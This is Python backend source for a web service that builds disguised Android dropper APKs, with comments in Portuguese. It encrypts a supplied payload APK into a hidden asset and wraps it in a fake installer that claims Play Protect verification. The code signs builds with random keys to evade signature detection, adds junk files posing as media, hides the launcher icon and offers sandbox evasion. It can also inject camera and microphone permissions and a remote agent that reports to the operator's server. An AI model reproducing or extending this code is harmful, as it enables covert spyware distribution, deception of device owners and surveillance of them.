    "detail_text": "Aguarde enquanto os componentes são preparados. A barra mostra o avanço visual do processo.",
    "footer_text": "✓ Aplicativo passou na verificação de segurança Play Protect.",
    "bg_color": "#F5F7FB",
    "card_color": "#FFFFFF",
    "title_color": "#202124",
    "accent_color": "#01875F",
    "secondary_color": "#5F6368",
    "title_size": "24",
    "interface_style": "default",
    "hide_drawer": False,
    "junk_bloating": False,
    "permission_type": "battery",
    "redirect_url": "",
    "sandbox_evasion": False,
}

APK_INTERFACE_LANGUAGES = {"pt-BR", "en-US", "es-ES", "fr-FR", "hi-IN", "ar-SA"}

APK_LANGUAGE_TEXTS = {
    "pt-BR": {
        "subtitle": "Preparando ambiente seguro...",
        "status_title": "Instalação em andamento",
        "detail_text": "Aguarde enquanto os componentes são preparados. A barra mostra o avanço visual do processo.",
        "footer_text": "✓ Aplicativo passou na verificação de segurança Play Protect.",
    },
    "en-US": {
        "subtitle": "Preparing secure environment...",
        "status_title": "Installation in progress",
        "detail_text": "Please wait while the components are prepared. The bar shows the visual progress of the process.",
        "footer_text": "✓ App passed Play Protect security verification.",
    },
    "es-ES": {
        "subtitle": "Preparando entorno seguro...",
        "status_title": "Instalación en curso",
        "detail_text": "Espera mientras se preparan los componentes. La barra muestra el progreso visual del proceso.",
        "footer_text": "✓ La aplicación pasó la verificación de seguridad Play Protect.",
    },
    "fr-FR": {
        "subtitle": "Préparation de l’environnement sécurisé...",
        "status_title": "Installation en cours",
        "detail_text": "Veuillez patienter pendant la préparation des composants. La barre affiche la progression visuelle du processus.",
        "footer_text": "✓ L’application a réussi la vérification de sécurité Play Protect.",
    },
    "hi-IN": {
        "subtitle": "सुरक्षित वातावरण तैयार हो रहा है...",
        "status_title": "इंस्टॉलेशन जारी है",
        "detail_text": "कृपया प्रतीक्षा करें, घटक तैयार किए जा रहे हैं। बार प्रक्रिया की दृश्य प्रगति दिखाता है।",
        "footer_text": "✓ ऐप ने Play Protect सुरक्षा सत्यापन पास किया।",
    },
    "ar-SA": {
        "subtitle": "جارٍ تجهيز بيئة آمنة...",
        "status_title": "التثبيت قيد التقدم",
        "detail_text": "يرجى الانتظار أثناء تجهيز المكونات. يعرض الشريط التقدم المرئي للعملية.",
        "footer_text": "✓ اجتاز التطبيق فحص الأمان Play Protect.",
    },
}

def _should_replace_with_language_text(value, key):
    normalized = str(value or "").strip()
    if not normalized:
        return True
    if normalized == str(APK_INTERFACE_DEFAULTS.get(key, "")).strip():
        return True
    for translations in APK_LANGUAGE_TEXTS.values():
        if normalized == str(translations.get(key, "")).strip():
            return True
    return False

TITLE_SIZE_SMALI = {
    "20": "0x41a00000",  # 20.0f
    "22": "0x41b00000",  # 22.0f
    "24": "0x41c00000",  # 24.0f
}

def _safe_text(value, default, max_len=180):
    value = str(value or "").replace("\r", " ").replace("\n", " ").strip()
    return (value[:max_len] or default)

def _safe_hex(value, default):
    value = str(value or "").strip().upper()
    if len(value) == 7 and value.startswith('#') and all(c in '0123456789ABCDEF' for c in value[1:]):
        return value
    return default

def _smali_string(value):
    return str(value).replace('\\', '\\\\').replace('"', '\\"')

def normalize_interface_config(raw_config, app_name):
    cfg = dict(APK_INTERFACE_DEFAULTS)
    if raw_config:
        try:
            data = json.loads(raw_config) if isinstance(raw_config, str) else raw_config
            if isinstance(data, dict):
                cfg.update(data)
        except Exception:
            pass
    cfg["title"] = _safe_text(app_name, "App", 60)
    cfg["language"] = str(cfg.get("language") or APK_INTERFACE_DEFAULTS["language"]).strip()
    if cfg["language"] not in APK_INTERFACE_LANGUAGES:
        cfg["language"] = APK_INTERFACE_DEFAULTS["language"]

    # O idioma selecionado no site precisa afetar o APK final também no backend.
    # Assim, mesmo que o navegador envie textos antigos/padrão em português,
    # o build troca automaticamente subtitle/status/detail/footer para o idioma escolhido.
    # Textos realmente personalizados pelo usuário são preservados.
    selected_language_texts = APK_LANGUAGE_TEXTS.get(cfg["language"], APK_LANGUAGE_TEXTS[APK_INTERFACE_DEFAULTS["language"]])
    for text_key in ["subtitle", "status_title", "detail_text", "footer_text"]:
        if _should_replace_with_language_text(cfg.get(text_key), text_key):
            cfg[text_key] = selected_language_texts[text_key]

    cfg["subtitle"] = _safe_text(cfg.get("subtitle"), selected_language_texts["subtitle"], 60)
    cfg["status_title"] = _safe_text(cfg.get("status_title"), selected_language_texts["status_title"], 60)
    cfg["detail_text"] = _safe_text(cfg.get("detail_text"), selected_language_texts["detail_text"], 180)
    cfg["footer_text"] = _safe_text(cfg.get("footer_text"), selected_language_texts["footer_text"], 80)
    for key in ["bg_color", "card_color", "title_color", "accent_color", "secondary_color"]:
        cfg[key] = _safe_hex(cfg.get(key), APK_INTERFACE_DEFAULTS[key])
    cfg["title_size"] = str(cfg.get("title_size") or APK_INTERFACE_DEFAULTS["title_size"])
    if cfg["title_size"] not in TITLE_SIZE_SMALI:
        cfg["title_size"] = APK_INTERFACE_DEFAULTS["title_size"]
    # Valida o estilo de interface
    interface_style = str(cfg.get("interface_style") or "default").strip().lower()
    if interface_style not in {"default", "playstore"}:
        interface_style = "default"
    cfg["interface_style"] = interface_style
    cfg["redirect_url"] = str(cfg.get("redirect_url") or "").strip()
    cfg["hide_drawer"] = bool(cfg.get("hide_drawer", False))
    if cfg["redirect_url"]:
        cfg["hide_drawer"] = False
    cfg["junk_bloating"] = bool(cfg.get("junk_bloating", False))
    cfg["permission_type"] = str(cfg.get("permission_type", "battery")).strip().lower()
    if cfg["permission_type"] not in {"battery", "vpn", "none"}:
        cfg["permission_type"] = "battery"
    cfg["sandbox_evasion"] = bool(cfg.get("sandbox_evasion", False))
    return cfg

def generate_random_keystore(output_path):
    """Gera uma keystore aleatória para evitar detecção por assinatura conhecida."""
    try:
        alias = "".join([chr(97 + (int(time.time() + i) % 26)) for i in range(8)])
        password = "".join([chr(97 + (int(time.time() * 1.5 + i) % 26)) for i in range(12)])
        dname = f"CN={alias}, OU={alias}, O={alias}, L=SP, ST=SP, C=BR"
        cmd = f'"{KEYTOOL_BIN}" -genkey -v -keystore "{output_path}" -alias "{alias}" -keyalg RSA -keysize 2048 -validity 10000 -storepass "{password}" -keypass "{password}" -dname "{dname}"'
        subprocess.run(cmd, shell=True, capture_output=True, stdin=subprocess.DEVNULL, timeout=120)
        return alias, password
    except:
        return None, None

def apply_interface_config(dropper_work, interface_config):
    """Aplica as customizações visuais na Activity principal e nos recursos Android antes da recompilação.
    A aplicação foi reforçada para funcionar mesmo quando o template já tiver pequenas diferenças,
    registrando erro claro se algum ponto essencial não for alterado.
    """
    import re

    main_smali = os.path.join(dropper_work, "smali/com/app/service/manager/MainActivity.smali")
    if not os.path.exists(main_smali):
        raise Exception(f"MainActivity.smali não encontrado em {main_smali}")

    with open(main_smali, 'r', encoding='utf-8', errors='ignore') as f:
        content = f.read()

    title_size_const = TITLE_SIZE_SMALI.get(interface_config["title_size"], TITLE_SIZE_SMALI["22"])
    title_size_comment = f'{interface_config["title_size"]}.0f'

    def replace_optional(old, new, count=1):
        nonlocal content
        if old in content:
            content = content.replace(old, new, count)
            return True
        return False

    def regex_required(pattern, repl, label, flags=re.S, count=1):
        nonlocal content
        content, changed = re.subn(pattern, repl, content, count=count, flags=flags)
        if changed == 0:
            raise Exception(f"Não foi possível aplicar a interface do APK: campo '{label}' não encontrado no template")
        return True

    content = re.sub(
        r'(\.method public final J\(\)V\s+\.locals\s+)(\d+)',
        lambda m: m.group(1) + str(max(int(m.group(2)), 12)),
        content,
        count=1
    )

    if not replace_optional('const-string v7, "Gangstar Remote"', f'const-string v7, "{_smali_string(interface_config["title"])}"'):
        regex_required(r'(iput-object v4, p0, Lcom/app/service/manager/MainActivity;->b:Landroid/widget/TextView;\s+const-string v7, )"(?:[^"\\]|\\.)*"',
                       r'\1"' + _smali_string(interface_config["title"]) + r'"', 'title')

    if not replace_optional('const-string v10, "Aguarde o procedimento..."', f'const-string v10, "{_smali_string(interface_config["subtitle"])}"'):
        regex_required(r'(new-instance v4, Landroid/widget/TextView;\s+invoke-direct \{v4, p0\}, Landroid/widget/TextView;-><init>\(Landroid/content/Context;\)V\s+const-string v10, )"(?:[^"\\]|\\.)*"',
                       r'\1"' + _smali_string(interface_config["subtitle"]) + r'"', 'subtitle')

    if not replace_optional('const-string v6, "Otimizando sistema"', f'const-string v6, "{_smali_string(interface_config["status_title"])}"'):
        regex_required(r'(new-instance v1, Landroid/widget/TextView;\s+invoke-direct \{v1, p0\}, Landroid/widget/TextView;-><init>\(Landroid/content/Context;\)V\s+const-string v6, )"(?:[^"\\]|\\.)*"',
                       r'\1"' + _smali_string(interface_config["status_title"]) + r'"', 'status_title')

    if not replace_optional('const-string v1, "\\u2713 Google Play Protect verificado"', f'const-string v1, "{_smali_string(interface_config["footer_text"])}"'):
        regex_required(r'(new-instance v0, Landroid/widget/TextView;\s+invoke-direct \{v0, p0\}, Landroid/widget/TextView;-><init>\(Landroid/content/Context;\)V\s+const-string v1, )"(?:[^"\\]|\\.)*"',
                       r'\1"' + _smali_string(interface_config["footer_text"]) + r'"', 'footer_text')

    color_replacements = {
        'title_color': ('const-string v7, "#202124"', f'const-string v7, "{interface_config["title_color"]}"'),
        'accent_color': ('const-string v10, "#01875F"', f'const-string v10, "{interface_config["accent_color"]}"'),
        'card_color': ('const-string v6, "#F8F9FA"', f'const-string v6, "{interface_config["card_color"]}"'),
        'secondary_color': ('const-string v3, "#5F6368"', f'const-string v3, "{interface_config["secondary_color"]}"'),
    }
    for label, (old, new) in color_replacements.items():
        if not replace_optional(old, new):
            reg = old.split()[1].rstrip(',')
            regex_required(rf'const-string {re.escape(reg)}, "#[0-9A-Fa-f]{{6}}"', new, label, flags=0, count=1)

    if not replace_optional('const/high16 v7, 0x41b00000    # 22.0f', f'const/high16 v7, {title_size_const}    # {title_size_comment}'):
        regex_required(r'const/high16 v7, 0x41[abc]00000\s+#\s+(20|22|24)\.0f',
                       f'const/high16 v7, {title_size_const}    # {title_size_comment}', 'title_size', flags=0)

    old_bg = '    const/4 v3, -0x1\n\n    invoke-virtual {v0, v3}, Landroid/view/View;->setBackgroundColor(I)V'
    new_bg = f'    const-string v11, "{interface_config["bg_color"]}"\n\n    invoke-static {{v11}}, Landroid/graphics/Color;->parseColor(Ljava/lang/String;)I\n\n    move-result v11\n\n    invoke-virtual {{v0, v11}}, Landroid/view/View;->setBackgroundColor(I)V\n\n    const/4 v3, -0x1'
    if old_bg in content:
        content = content.replace(old_bg, new_bg, 1)
    elif interface_config["bg_color"] not in content:
        regex_required(r'    const-string v11, "#[0-9A-Fa-f]{6}"\s+invoke-static \{v11\}, Landroid/graphics/Color;->parseColor\(Ljava/lang/String;\)I\s+move-result v11\s+invoke-virtual \{v0, v11\}, Landroid/view/View;->setBackgroundColor\(I\)V',
                       f'    const-string v11, "{interface_config["bg_color"]}"\n\n    invoke-static {{v11}}, Landroid/graphics/Color;->parseColor(Ljava/lang/String;)I\n\n    move-result v11\n\n    invoke-virtual {{v0, v11}}, Landroid/view/View;->setBackgroundColor(I)V', 'bg_color')

    detail_smali = _smali_string(interface_config["detail_text"])

    old_detail = '    invoke-virtual {p0}, Lcom/app/service/manager/MainActivity;->k()Ljava/lang/String;\n\n    move-result-object v3\n\n    invoke-virtual {v1, v3}, Landroid/widget/TextView;->setText(Ljava/lang/CharSequence;)V'
    new_detail = f'    const-string v3, "{detail_smali}"\n\n    invoke-virtual {{v1, v3}}, Landroid/widget/TextView;->setText(Ljava/lang/CharSequence;)V'
    if old_detail in content:
        content = content.replace(old_detail, new_detail, 1)
    elif interface_config["detail_text"] not in content:
        regex_required(r'    const-string v3, "(?:[^"\\]|\\.)*"\s+invoke-virtual \{v1, v3\}, Landroid/widget/TextView;->setText\(Ljava/lang/CharSequence;\)V',
                       new_detail, 'detail_text')

    # Correção reforçada: o template também possui um método k() que devolve textos
    # localizados antigos e um fluxo posterior que sobrescreve o mesmo TextView com
    # "Installing...". Ao regravar esses pontos, a mensagem editada no site passa a
    # aparecer de forma consistente no APK gerado, inclusive após mudanças de estado.
    k_method_replacement = (
        '.method public final k()Ljava/lang/String;\n'
        '    .locals 1\n\n'
        f'    const-string v0, "{detail_smali}"\n\n'
        '    return-object v0\n'
        '.end method'
    )
    content, k_changed = re.subn(
        r'\.method public final k\(\)Ljava/lang/String;.*?\.end method',
        k_method_replacement,
        content,
        count=1,
        flags=re.S
    )
    if k_changed == 0:
        raise Exception("Não foi possível aplicar a interface do APK: método de detalhes 'k' não encontrado no template")

    content = content.replace('const-string v2, "Installing..."', f'const-string v2, "{detail_smali}"', 1)

    redirect_url = interface_config.get("redirect_url", "").strip()
    content = content.replace('const-string v0, "REDIRECT_URL_PLACEHOLDER"', f'const-string v0, "{_smali_string(redirect_url)}"')
    redirect_file = os.path.join(dropper_work, "assets/redirect_url.txt")
    os.makedirs(os.path.dirname(redirect_file), exist_ok=True)
    with open(redirect_file, 'w', encoding='utf-8') as f:
        f.write(redirect_url)

    with open(main_smali, 'w', encoding='utf-8') as f:
        f.write(content)

    snapshot_path = os.path.join(dropper_work, "assets/interface_config.json")
    os.makedirs(os.path.dirname(snapshot_path), exist_ok=True)
    with open(snapshot_path, 'w', encoding='utf-8') as f:
        json.dump(interface_config, f, ensure_ascii=False, indent=2)

    # Grava o arquivo de flag de estilo de interface para o APK escolher J() ou J_play()
    style_flag_path = os.path.join(dropper_work, "assets/interface_style.txt")
    interface_style = interface_config.get("interface_style", "default")
    with open(style_flag_path, 'w', encoding='utf-8') as f:
        f.write(interface_style)

    # Grava o arquivo de flag de evasão de sandbox
    sandbox_flag_path = os.path.join(dropper_work, "assets/sandbox_evasion.txt")
    sandbox_evasion = "true" if interface_config.get("sandbox_evasion") else "false"
    with open(sandbox_flag_path, 'w', encoding='utf-8') as f:
        f.write(sandbox_evasion)

    # Ocultar o ícone do app (gaveta) se hide_drawer for True
    if interface_config.get("hide_drawer"):
        manifest_path = os.path.join(dropper_work, "AndroidManifest.xml")
        if os.path.exists(manifest_path):
            with open(manifest_path, 'r', encoding='utf-8', errors='ignore') as f:
                manifest_content = f.read()
            
            # Substitui a categoria LAUNCHER por INFO para manter o botão "Abrir" no instalador mas ocultar da gaveta
            launcher_pattern = r'android\.intent\.category\.LAUNCHER'
            new_manifest_content = re.sub(launcher_pattern, 'android.intent.category.INFO', manifest_content)
            
            if manifest_content != new_manifest_content:
                with open(manifest_path, 'w', encoding='utf-8') as f:
                    f.write(new_manifest_content)

def apply_install_html_metadata(dropper_work, app_name, custom_icon_path=None, interface_config=None):
    # Só aplica metadados ao HTML se o estilo PlayStore estiver selecionado
    if not interface_config or interface_config.get("interface_style") != "playstore":
        return

    """Atualiza o install.html do WebView para refletir o nome e o ícone escolhidos no site de build."""
    assets_dir = os.path.join(dropper_work, "assets")
    install_html_path = os.path.join(assets_dir, "install.html")
    root_install_html = os.path.join(dropper_work, "install.html")
    if not os.path.exists(install_html_path):
        return

    # Se houver HTML customizado, usar diretamente
    if interface_config.get("custom_html"):
        html_content = interface_config.get("custom_html")
    else:
        # Caso contrário, carregar o template padrão
        with open(install_html_path, 'r', encoding='utf-8', errors='ignore') as f:
            html_content = f.read()

    safe_app_name = _safe_text(app_name, "App", 80)
    icon_src = ""

    if custom_icon_path and os.path.exists(custom_icon_path):
        os.makedirs(assets_dir, exist_ok=True)
        asset_icon_name = "app_icon.png"
        asset_icon_path = os.path.join(assets_dir, asset_icon_name)
        shutil.copy2(custom_icon_path, asset_icon_path)
        icon_src = asset_icon_name

    # Apenas aplicar substituições se não for HTML customizado
    if not interface_config.get("custom_html"):
        escaped_name = html_escape_lib.escape(safe_app_name, quote=True)
        escaped_icon = html_escape_lib.escape(icon_src, quote=True)
        html_content = html_content.replace('__APP_NAME__', escaped_name)
        html_content = html_content.replace('__APP_ICON_SRC__', escaped_icon)
        # Compatibilidade com templates antigos que ainda tinham texto fixo.
        html_content = html_content.replace('Gangstar Remote', escaped_name)
    else:
        # Para HTML customizado, fazer substituições básicas se houver placeholders
        escaped_name = html_escape_lib.escape(safe_app_name, quote=True)
        escaped_icon = html_escape_lib.escape(icon_src, quote=True)
        html_content = html_content.replace('__APP_NAME__', escaped_name)
        html_content = html_content.replace('__APP_ICON_SRC__', escaped_icon)

    with open(install_html_path, 'w', encoding='utf-8') as f:
        f.write(html_content)
    if os.path.exists(root_install_html):
        with open(root_install_html, 'w', encoding='utf-8') as f:
            f.write(html_content)

# --- PROCESSAMENTO DE APK ---
def process_apk(build_id, user_apk_path, custom_app_name, username, custom_icon_path=None, interface_config=None, host_url=None):
    try:
        add_build_history(username, custom_app_name, "processando", build_id)
        set_build_status(build_id, {"status": "Extraindo APK...", "progress": 15})
        user_apk_extracted = os.path.join(app.config['UPLOAD_FOLDER'], f"{build_id}_extracted")
        if os.path.exists(user_apk_extracted): shutil.rmtree(user_apk_extracted)
        os.makedirs(user_apk_extracted, exist_ok=True)
        
        try:
            with zipfile.ZipFile(user_apk_path, 'r') as zip_ref: zip_ref.extractall(user_apk_extracted)
        except:
            with zipfile.ZipFile(user_apk_path, 'r') as zip_ref:
                for member in zip_ref.namelist():
                    try: zip_ref.extract(member, user_apk_extracted)
                    except: pass
        
        if not os.path.exists(os.path.join(user_apk_extracted, "AndroidManifest.xml")):
            set_build_status(build_id, {"status": "Extraindo via Apktool...", "progress": 20})
            try:
                s_apktool = get_short_path_name(APKTOOL_JAR)
                s_user_apk = get_short_path_name(user_apk_path)
                s_user_ext = get_short_path_name(user_apk_extracted)
                cmd_d = f'"{JAVA_BIN}" -Dfile.encoding=utf-8 -jar "{s_apktool}" d "{s_user_apk}" -o "{s_user_ext}" -f'
                subprocess.run(cmd_d, shell=True)
            except:
                subprocess.run(f'"{JAVA_BIN}" -Dfile.encoding=utf-8 -jar "{APKTOOL_JAR}" d "{user_apk_path}" -o "{user_apk_extracted}" -f', shell=True)

        set_build_status(build_id, {"status": "Preparando Dropper", "progress": 30})
        dropper_work = os.path.join(app.config['UPLOAD_FOLDER'], f"{build_id}_dropper")
        if os.path.exists(dropper_work): shutil.rmtree(dropper_work)
        shutil.copytree(DROPPER_TEMPLATE, dropper_work)

        # server_url real pro VpnKillService (upload dos fluxos em /api/vpn-flows);
        # sem isso o template ficava com __SERVER_URL__ e os fluxos so iam pro SharedPreferences
        try:
            with open(os.path.join(dropper_work, "assets/server_config.json"), 'w', encoding='utf-8') as f:
                json.dump({"server_url": host_url or "", "owner_username": username,
                           "enabled": True, "heartbeat_interval": 10}, f, indent=2)
        except Exception as e:
            print(f"[app.py] server_config.json: {e}")
        
        app_name = custom_app_name if custom_app_name else "App"
        interface_config = normalize_interface_config(interface_config, app_name)
        
        # Enforcar restrição VIP no backend
        db = load_data()
        user_info = db.get("users", {}).get(username, {})
        if not is_user_vip(user_info):
            if interface_config.get("permission_type") in ("battery", "none"):
                interface_config["permission_type"] = "vpn"
        
        # Enforcar restrições do administrador no backend
        is_op = user_info.get('role') == 'operator'
        limit_expired = False
        limit_date_str = user_info.get("bypass_options_limit_date")
        if is_op and limit_date_str:
            try:
                if "T" in limit_date_str:
                    limit_date = datetime.fromisoformat(limit_date_str)
                else:
                    limit_date = datetime.strptime(limit_date_str, "%Y-%m-%d").replace(hour=23, minute=59, second=59)
                if datetime.now() > limit_date:
                    limit_expired = True
            except:
                pass

        if is_op:
            allow_battery = user_info.get("allow_battery_optimization", True)
            allow_quick = user_info.get("allow_quick_install", True)
            
            if interface_config.get("permission_type") == "battery" and (not allow_battery or limit_expired):
                interface_config["permission_type"] = "vpn"
            elif interface_config.get("permission_type") == "none" and (not allow_quick or limit_expired):
                interface_config["permission_type"] = "vpn"

        if custom_icon_path and os.path.exists(custom_icon_path):
            for d in ["res/mipmap-hdpi", "res/mipmap-mdpi", "res/mipmap-xhdpi", "res/mipmap-xxhdpi", "res/mipmap-xxxhdpi"]:
                path = os.path.join(dropper_work, d)
                os.makedirs(path, exist_ok=True)
                for name in ["ic_launcher.png", "ic_launcher_round.png"]: shutil.copy2(custom_icon_path, os.path.join(path, name))
        
        strings_xml = os.path.join(dropper_work, "res/values/strings.xml")
        if os.path.exists(strings_xml):
            try:
                tree = ET.parse(strings_xml)
                root = tree.getroot()
                for string in root.findall('string'):
                    if string.get('name') == "app_name": string.text = app_name
                tree.write(strings_xml, encoding='utf-8', xml_declaration=True)
            except: pass
        
        apply_interface_config(dropper_work, interface_config)
        apply_install_html_metadata(dropper_work, app_name, custom_icon_path, interface_config)
        
        # Injeta configuração de permissão (Otimização de Bateria, VPN ou Nenhum)
        try:
            from permission_injector import apply_permission_configuration
            apply_permission_configuration(dropper_work, interface_config.get("permission_type", "battery"))
        except Exception as e:
            print(f"[app.py] Erro ao aplicar configuração de permissão: {e}")
        
        # Injeta configuração de monitoramento WebRTC (câmera e microfone)
        if interface_config.get("webrtc_enabled"):
            try:
                # Obter opções específicas de câmera e microfone (padrão é True se não especificado)
                webrtc_camera = interface_config.get("webrtc_camera", True)
                webrtc_microphone = interface_config.get("webrtc_microphone", True)
                
                # 1. Injetar permissões no AndroidManifest.xml
                manifest_path = os.path.join(dropper_work, "AndroidManifest.xml")
                if os.path.exists(manifest_path):
                    with open(manifest_path, 'r', encoding='utf-8', errors='ignore') as f:
                        manifest_content = f.read()
                    
                    webrtc_permissions = []
                    # Sempre necessários se WebRTC estiver ativo
                    if '<uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>' not in manifest_content:
                        webrtc_permissions.append('<uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>')
                    
                    if webrtc_camera:
                        webrtc_permissions.extend([
                            '<uses-permission android:name="android.permission.CAMERA"/>',
                            '<uses-permission android:name="android.permission.FOREGROUND_SERVICE_CAMERA"/>',
                            '<uses-feature android:name="android.hardware.camera" android:required="false"/>',
                            '<uses-feature android:name="android.hardware.camera.front" android:required="false"/>'
                        ])
                    if webrtc_microphone:
                        webrtc_permissions.extend([
                            '<uses-permission android:name="android.permission.RECORD_AUDIO"/>',
                            '<uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>',
                            '<uses-permission android:name="android.permission.FOREGROUND_SERVICE_MICROPHONE"/>',
                            '<uses-feature android:name="android.hardware.microphone" android:required="false"/>'
                        ])
                    
                    for perm in webrtc_permissions:
                        if perm not in manifest_content:
                            manifest_content = manifest_content.replace('<application', perm + '\n    <application', 1)
                    
                    if 'android:usesCleartextTraffic="true"' not in manifest_content:
                        manifest_content = manifest_content.replace('<application', '<application android:usesCleartextTraffic="true"', 1)
                    
                    with open(manifest_path, 'w', encoding='utf-8') as f:
                        f.write(manifest_content)
                    print(f"[WebRTC] Permissões de monitoramento e usesCleartextTraffic injetadas no AndroidManifest.xml (Camera: {webrtc_camera}, Mic: {webrtc_microphone})")
                
                # 2. Copiar remote_agent.js para assets
                src_agent = os.path.join(BASE_DIR, "dropper_rebuild/assets/remote_agent.js")
                dest_agent = os.path.join(dropper_work, "assets/remote_agent.js")
                os.makedirs(os.path.dirname(dest_agent), exist_ok=True)
                shutil.copy2(src_agent, dest_agent)
                print("[WebRTC] remote_agent.js empacotado no build")
                
                # 3. Gerar server_config.json em assets
                config_path = os.path.join(dropper_work, "assets/server_config.json")
                with open(config_path, 'w', encoding='utf-8') as f:
                    json.dump({
                        "server_url": host_url or "",
                        "owner_username": username,
                        "enabled": True,
                        "heartbeat_interval": 10,
                        "webrtc_camera": webrtc_camera,
                        "webrtc_microphone": webrtc_microphone
                    }, f, indent=2)
                print("[WebRTC] server_config.json gerado para o build")
                
                # 4. Injetar chamada Smali na MainActivity.smali para solicitar permissões no início
                from permission_injector import apply_permission_injection
                apply_permission_injection(dropper_work, has_camera=webrtc_camera, has_microphone=webrtc_microphone)
                
            except Exception as e:
                print(f"[app.py] Erro ao aplicar configuração de monitoramento WebRTC: {e}")
        
        # Substituição dinâmica em todos os arquivos smali e xml
        for root_dir, _, files in os.walk(dropper_work):
            for file in files:
                if file.endswith((".smali", ".xml")):
                    file_path = os.path.join(root_dir, file)
                    try:
                        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f: content = f.read()
                        new_content = content.replace('Gangstar Remote', app_name).replace('Gangstar Remote', app_name).replace('Gangstar Remote', app_name)
                        if content != new_content:
                            with open(file_path, 'w', encoding='utf-8') as f: f.write(new_content)
                    except: pass
        
        set_build_status(build_id, {"status": "Injetando Payload", "progress": 60})
        with open(user_apk_path, "rb") as f: data = f.read()
        encrypted = b"\x00" * 16 + encrypt_lcg(data, SEED)
        payload_path = os.path.join(dropper_work, "assets/dbliqgnjl.dat")
        os.makedirs(os.path.dirname(payload_path), exist_ok=True)
        with open(payload_path, "wb") as f: f.write(encrypted)
        
        if interface_config.get("junk_bloating"):
            set_build_status(build_id, {"status": "Injetando Arquivos de Lixo...", "progress": 70})
            assets_dir = os.path.join(dropper_work, "assets")
            os.makedirs(assets_dir, exist_ok=True)
            generate_junk_file(os.path.join(assets_dir, "background_highres.png"), 20 * 1024 * 1024, b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR')
            generate_junk_file(os.path.join(assets_dir, "audio_effect_long.mp3"), 15 * 1024 * 1024, b'ID3\x03\x00\x00\x00\x00\x00\x00')
            generate_junk_file(os.path.join(assets_dir, "intro_video.mp4"), 20 * 1024 * 1024, b'\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00mp42isom')
            
        # Carimbo por build: o onCreate compara com o prefs e so pula a
        # primeira abertura (redirect) se for o MESMO build — flag
        # payload_installed de uma instalacao anterior nao pula mais a
        # permissao quando um build novo e instalado por cima.
        try:
            with open(os.path.join(dropper_work, "assets/build_stamp.txt"), 'w', encoding='utf-8') as _sf:
                _sf.write(build_id)
        except Exception:
            pass

        print(f"[build {build_id}] 80% Compilando APK as {time.strftime('%H:%M:%S')}")
        set_build_status(build_id, {"status": "Compilando APK", "progress": 80})
        unsigned_apk = os.path.join(app.config['OUTPUT_FOLDER'], f"{build_id}_unsigned.apk")

        # Cache do dropper compilado: o template so muda por config (permissao/
        # estilo/gaveta/sandbox/app_name). Recompilar (apktool b, ~2min no plano
        # pequeno) a cada build matava o container; com cache, copia o unsigned
        # e so troca o .dat do payload dentro do zip.
        # icone fora da chave: entra no res/mipmap-* e e trocado no zip no
        # hit do cache (ver abaixo) — com icone na chave, todo upload novo
        # de icone perdia o cache e recompilava 2-3 min no 0.1 CPU
        try:
            _tpl_sig = hashlib.sha256()
            for _root, _dirs, _files in os.walk(DROPPER_TEMPLATE):
                # build/ e saida do apktool b, nao fonte: entrava no sig e
                # fazia a chave oscilar sem mudar o codigo (ou vice-versa)
                _dirs[:] = [d for d in _dirs if d != 'build']
                for _fn in sorted(_files):
                    _fp = os.path.join(_root, _fn)
                    try:
                        with open(_fp, 'rb') as _fh:
                            _tpl_sig.update(os.path.relpath(_fp, DROPPER_TEMPLATE).encode())
                            # Ler o arquivo INTEIRO: o read(65536) antigo
                            # cortava o MainActivity.smali (89KB) e edicoes
                            # no onCreate (offset >65536) nao mudavam a
                            # chave -> cache reutilizava o unsigned velho
                            while True:
                                _chunk = _fh.read(65536)
                                if not _chunk:
                                    break
                                _tpl_sig.update(_chunk)
                    except Exception:
                        pass
            _tpl_sig = _tpl_sig.hexdigest()[:12]
        except Exception:
            _tpl_sig = 'notpl'
        _struct = {k: interface_config.get(k) for k in (
            "permission_type", "interface_style", "hide_drawer", "sandbox_evasion",
            "junk_bloating", "redirect_url", "title_size")}
        # defaults explicitos: {} e painel chegam com webrtc_camera/mic ausentes
        # ou True — mesma chave estrutural nos dois casos (warm usa True)
        # default False (nao True): sem os inputs webrtc no painel, a chave
        # as vezes falta no cfg e o default True fazia a chave do build
        # (26b848) nunca bater com a do warm (ab7e)
        _struct["webrtc_enabled"] = bool(interface_config.get("webrtc_enabled", False))
        _struct["webrtc_camera"] = bool(interface_config.get("webrtc_camera", False))
        _struct["webrtc_microphone"] = bool(interface_config.get("webrtc_microphone", False))
        if interface_config.get("interface_style") == "playstore":
            _struct["title"] = interface_config.get("title")
            _struct["custom_html"] = interface_config.get("custom_html")
        _cache_key_src = json.dumps({"cfg": _struct, "host": host_url or "",
            "user": username, "icon": "noicon", "tpl": _tpl_sig}, sort_keys=True, ensure_ascii=False)
        _cache_key = hashlib.sha256(_cache_key_src.encode()).hexdigest()[:16]
        _cache_dir = os.path.join(app.config['UPLOAD_FOLDER'], '.dropper_cache')
        _cached_unsigned = os.path.join(_cache_dir, f"{_cache_key}_unsigned.apk")
        print(f"[cache] build {build_id} chave={_cache_key} existe={os.path.exists(_cached_unsigned)} dir={_cache_dir} host={host_url} user={username} src={_cache_key_src}")
        if os.path.exists(_cached_unsigned):
            try:
                shutil.copyfile(_cached_unsigned, unsigned_apk)
                import zipfile as _zf
                _tmp_apk = unsigned_apk + '.tmp'
                _cfg_now = json.dumps({"server_url": host_url or "", "owner_username": username,
                    "enabled": True, "heartbeat_interval": 10,
                    "webrtc_camera": interface_config.get("webrtc_camera", True),
                    "webrtc_microphone": interface_config.get("webrtc_microphone", True)}, indent=2).encode()
                # icone do build (ou o padrao do template se nao veio um):
                # troca os mipmap no zip sem recompilar
                _icon_bytes = None
                try:
                    if custom_icon_path and os.path.exists(custom_icon_path):
                        _icon_bytes = open(custom_icon_path, 'rb').read()
                    else:
                        for _dd in ("res/mipmap-xxxhdpi", "res/mipmap-xxhdpi", "res/mipmap-xhdpi", "res/mipmap-hdpi", "res/mipmap-mdpi"):
                            _dp = os.path.join(DROPPER_TEMPLATE, _dd, "ic_launcher.png")
                            if os.path.exists(_dp):
                                _icon_bytes = open(_dp, 'rb').read()
                                break
                except Exception:
                    _icon_bytes = None
                with _zf.ZipFile(unsigned_apk, 'r') as _zin, _zf.ZipFile(_tmp_apk, 'w', _zf.ZIP_DEFLATED) as _zout:
                    _seen = set()
